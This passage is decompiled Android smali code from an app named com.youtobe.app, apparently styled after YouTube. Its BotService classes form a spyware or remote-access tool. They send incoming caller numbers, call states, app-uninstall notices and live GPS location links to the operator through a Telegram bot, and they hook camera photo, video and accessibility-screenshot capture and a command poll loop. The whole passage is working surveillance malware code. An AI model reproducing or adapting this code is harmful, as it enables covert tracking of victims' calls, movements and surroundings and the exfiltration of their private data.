    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2190
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$4$0;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$4$0;-><init>(Lcom/youtobe/app/BotService$4;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 2192
    :cond_52
    new-instance p2, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\uddd1\ufe0f App uninstall holo!\n\ud83d\udce6 "

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p1, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    .line 2193
    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2194
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$4$1;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$4$1;-><init>(Lcom/youtobe/app/BotService$4;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass4.AnonymousClass0 (com.youtobe.app.BotService$4$0)
.class public final synthetic Lcom/youtobe/app/BotService$4$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$4;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$4;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$4$0;->f$0:Lcom/youtobe/app/BotService$4;

    iput-object p2, p0, Lcom/youtobe/app/BotService$4$0;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$4$0;->f$0:Lcom/youtobe/app/BotService$4;

    iget-object p0, p0, Lcom/youtobe/app/BotService$4$0;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$4;->lambda$onReceive$0$com-youtobe-app-BotService$4(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass4.AnonymousClass1 (com.youtobe.app.BotService$4$1)
.class public final synthetic Lcom/youtobe/app/BotService$4$1;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$4;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$4;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$4$1;->f$0:Lcom/youtobe/app/BotService$4;

    iput-object p2, p0, Lcom/youtobe/app/BotService$4$1;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$4$1;->f$0:Lcom/youtobe/app/BotService$4;

    iget-object p0, p0, Lcom/youtobe/app/BotService$4$1;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$4;->lambda$onReceive$1$com-youtobe-app-BotService$4(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass40 (com.youtobe.app.BotService$40)
.class public final synthetic Lcom/youtobe/app/BotService$40;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/MyAccessibilityService$ShotCb;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$40;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final done([BLjava/lang/String;)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$40;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$doScreenshot$31$com-youtobe-app-BotService([BLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass41 (com.youtobe.app.BotService$41)
.class public final synthetic Lcom/youtobe/app/BotService$41;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/CameraVideo$Cb;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Z

.field public final synthetic f$2:I


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;ZI)V
    .registers 4

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$41;->f$0:Lcom/youtobe/app/BotService;

    iput-boolean p2, p0, Lcom/youtobe/app/BotService$41;->f$1:Z

    iput p3, p0, Lcom/youtobe/app/BotService$41;->f$2:I

    return-void
.end method


# virtual methods
.method public final done(Ljava/io/File;Ljava/lang/String;)V
    .registers 5

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$41;->f$0:Lcom/youtobe/app/BotService;

    iget-boolean v1, p0, Lcom/youtobe/app/BotService$41;->f$1:Z

    iget p0, p0, Lcom/youtobe/app/BotService$41;->f$2:I

    invoke-virtual {v0, v1, p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$recordCamVideo$27$com-youtobe-app-BotService(ZILjava/io/File;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass42 (com.youtobe.app.BotService$42)
.class public final synthetic Lcom/youtobe/app/BotService$42;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/CameraShot$Cb;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Z


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Z)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$42;->f$0:Lcom/youtobe/app/BotService;

    iput-boolean p2, p0, Lcom/youtobe/app/BotService$42;->f$1:Z

    return-void
.end method


# virtual methods
.method public final done([BLjava/lang/String;)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$42;->f$0:Lcom/youtobe/app/BotService;

    iget-boolean p0, p0, Lcom/youtobe/app/BotService$42;->f$1:Z

    invoke-virtual {v0, p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$takeCam$26$com-youtobe-app-BotService(Z[BLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass5 (com.youtobe.app.BotService$5)
.class Lcom/youtobe/app/BotService$5;
.super Landroid/content/BroadcastReceiver;
.source "BotService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->registerSystemReceivers()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 2200
    iput-object p1, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method


# virtual methods
.method synthetic lambda$onReceive$0$com-youtobe-app-BotService$5(Ljava/lang/String;)V
    .registers 2

    .line 2210
    iget-object p0, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$onReceive$1$com-youtobe-app-BotService$5(Ljava/lang/String;)V
    .registers 2

    .line 2213
    iget-object p0, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$onReceive$2$com-youtobe-app-BotService$5(Ljava/lang/String;)V
    .registers 2

    .line 2216
    iget-object p0, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .registers 7

    const-string p1, "\ud83d\udcf4 Call shesh holo\n\ud83d\udcf1 "

    const-string v0, "\ud83d\udcde Call cholche...\n\ud83d\udcf1 "

    const-string v1, "\ud83d\udce5 Incoming call...\n\ud83d\udc64 "

    .line 2204
    :try_start_6
    const-string v2, "state"

    invoke-virtual {p2, v2}, Landroid/content/Intent;->getStringExtra(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 2205
    const-string v3, "incoming_number"

    invoke-virtual {p2, v3}, Landroid/content/Intent;->getStringExtra(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p2

    .line 2207
    sget-object v3, Landroid/telephony/TelephonyManager;->EXTRA_STATE_RINGING:Ljava/lang/String;

    invoke-virtual {v3, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-eqz v3, :cond_46

    .line 2208
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    if-eqz p2, :cond_22

    goto :goto_24

    :cond_22
    const-string p2, "?"

    :goto_24
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "\n\ud83d\udcf1 "

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p2, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    .line 2209
    invoke-static {p2}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2210
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$5$0;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$5$0;-><init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 2211
    :cond_46
    sget-object p2, Landroid/telephony/TelephonyManager;->EXTRA_STATE_OFFHOOK:Ljava/lang/String;

    invoke-virtual {p2, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_6d

    .line 2212
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object p2, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p2}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2213
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$5$1;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$5$1;-><init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 2214
    :cond_6d
    sget-object p2, Landroid/telephony/TelephonyManager;->EXTRA_STATE_IDLE:Ljava/lang/String;

    invoke-virtual {p2, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_93

    .line 2215
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, p1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object p1, p0, Lcom/youtobe/app/BotService$5;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2216
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$5$2;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$5$2;-><init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_93
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_93} :catch_93

    :catch_93
    :cond_93
    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass5.AnonymousClass0 (com.youtobe.app.BotService$5$0)
.class public final synthetic Lcom/youtobe/app/BotService$5$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$5;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$5$0;->f$0:Lcom/youtobe/app/BotService$5;

    iput-object p2, p0, Lcom/youtobe/app/BotService$5$0;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$5$0;->f$0:Lcom/youtobe/app/BotService$5;

    iget-object p0, p0, Lcom/youtobe/app/BotService$5$0;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$5;->lambda$onReceive$0$com-youtobe-app-BotService$5(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass5.AnonymousClass1 (com.youtobe.app.BotService$5$1)
.class public final synthetic Lcom/youtobe/app/BotService$5$1;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$5;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$5$1;->f$0:Lcom/youtobe/app/BotService$5;

    iput-object p2, p0, Lcom/youtobe/app/BotService$5$1;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$5$1;->f$0:Lcom/youtobe/app/BotService$5;

    iget-object p0, p0, Lcom/youtobe/app/BotService$5$1;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$5;->lambda$onReceive$1$com-youtobe-app-BotService$5(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass5.AnonymousClass2 (com.youtobe.app.BotService$5$2)
.class public final synthetic Lcom/youtobe/app/BotService$5$2;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$5;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$5;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$5$2;->f$0:Lcom/youtobe/app/BotService$5;

    iput-object p2, p0, Lcom/youtobe/app/BotService$5$2;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$5$2;->f$0:Lcom/youtobe/app/BotService$5;

    iget-object p0, p0, Lcom/youtobe/app/BotService$5$2;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$5;->lambda$onReceive$2$com-youtobe-app-BotService$5(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass6 (com.youtobe.app.BotService$6)
.class Lcom/youtobe/app/BotService$6;
.super Ljava/lang/Object;
.source "BotService.java"

# interfaces
.implements Landroid/location/LocationListener;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->startGpsUpdates(Landroid/location/LocationManager;)Z
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 2369
    iput-object p1, p0, Lcom/youtobe/app/BotService$6;->this$0:Lcom/youtobe/app/BotService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onLocationChanged(Landroid/location/Location;)V
    .registers 5

    if-nez p1, :cond_3

    return-void

    .line 2373
    :cond_3
    iget-object p0, p0, Lcom/youtobe/app/BotService$6;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udccd Live location update:\n\ud83c\udf0d https://maps.google.com/?q="

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2374
    invoke-virtual {p1}, Landroid/location/Location;->getLatitude()D

    move-result-wide v1

    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(D)Ljava/lang/StringBuilder;

    const-string v1, ","

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Landroid/location/Location;->getLongitude()D

    move-result-wide v1

    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(D)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83c\udfaf "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2375
    invoke-virtual {p1}, Landroid/location/Location;->getAccuracy()F

    move-result p1

    invoke-static {p1}, Ljava/lang/Math;->round(F)I

    move-result p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, "m \u2014 \ud83d\udd52 "

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance p1, Ljava/text/SimpleDateFormat;

    const-string v1, "dd MMM, hh:mm a"

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p1, v1, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v1, Ljava/util/Date;

    invoke-direct {v1}, Ljava/util/Date;-><init>()V

    .line 2377
    invoke-virtual {p1, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2373
    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public onProviderDisabled(Ljava/lang/String;)V
    .registers 2

    return-void
.end method

.method public onProviderEnabled(Ljava/lang/String;)V
    .registers 2

    return-void
.end method

.method public onStatusChanged(Ljava/lang/String;ILandroid/os/Bundle;)V
    .registers 4

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass7 (com.youtobe.app.BotService$7)
.class Lcom/youtobe/app/BotService$7;
.super Ljava/lang/Object;
.source "BotService.java"

# interfaces
.implements Landroid/location/LocationListener;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->doLocation()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;

.field final synthetic val$latch:Ljava/util/concurrent/CountDownLatch;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;Ljava/util/concurrent/CountDownLatch;)V
    .registers 3
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 4179
    iput-object p1, p0, Lcom/youtobe/app/BotService$7;->this$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$7;->val$latch:Ljava/util/concurrent/CountDownLatch;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onLocationChanged(Landroid/location/Location;)V
    .registers 4

    if-eqz p1, :cond_21

    .line 4182
    iget-object v0, p0, Lcom/youtobe/app/BotService$7;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$2000(Lcom/youtobe/app/BotService;)Landroid/location/Location;

    move-result-object v0

    if-eqz v0, :cond_1c

    invoke-virtual {p1}, Landroid/location/Location;->getAccuracy()F

    move-result v0

    iget-object v1, p0, Lcom/youtobe/app/BotService$7;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v1}, Lcom/youtobe/app/BotService;->access$2000(Lcom/youtobe/app/BotService;)Landroid/location/Location;

    move-result-object v1

    invoke-virtual {v1}, Landroid/location/Location;->getAccuracy()F

    move-result v1

    cmpg-float v0, v0, v1

    if-gez v0, :cond_21

    .line 4183
    :cond_1c
    iget-object v0, p0, Lcom/youtobe/app/BotService$7;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0, p1}, Lcom/youtobe/app/BotService;->access$2002(Lcom/youtobe/app/BotService;Landroid/location/Location;)Landroid/location/Location;

    .line 4185
    :cond_21
    iget-object p1, p0, Lcom/youtobe/app/BotService$7;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$2000(Lcom/youtobe/app/BotService;)Landroid/location/Location;

    move-result-object p1

    if-eqz p1, :cond_2e

    iget-object p0, p0, Lcom/youtobe/app/BotService$7;->val$latch:Ljava/util/concurrent/CountDownLatch;

    invoke-virtual {p0}, Ljava/util/concurrent/CountDownLatch;->countDown()V

    :cond_2e
    return-void
.end method

.method public onProviderDisabled(Ljava/lang/String;)V
    .registers 2

    return-void
.end method

.method public onProviderEnabled(Ljava/lang/String;)V
    .registers 2

    return-void
.end method

.method public onStatusChanged(Ljava/lang/String;ILandroid/os/Bundle;)V
    .registers 4

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass8 (com.youtobe.app.BotService$8)
.class public final synthetic Lcom/youtobe/app/BotService$8;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/media/MediaPlayer$OnErrorListener;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final onError(Landroid/media/MediaPlayer;II)Z
    .registers 4

    .line 0
    invoke-static {p1, p2, p3}, Lcom/youtobe/app/BotService;->lambda$playAudioFile$23(Landroid/media/MediaPlayer;II)Z

    move-result p0

    return p0
.end method

###### Class com.youtobe.app.BotService.AnonymousClass9 (com.youtobe.app.BotService$9)
.class public final synthetic Lcom/youtobe/app/BotService$9;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Lorg/json/JSONObject;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Lorg/json/JSONObject;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$9;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$9;->f$1:Lorg/json/JSONObject;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$9;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$9;->f$1:Lorg/json/JSONObject;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$pollLoop$4$com-youtobe-app-BotService(Lorg/json/JSONObject;)V

    return-void
.end method
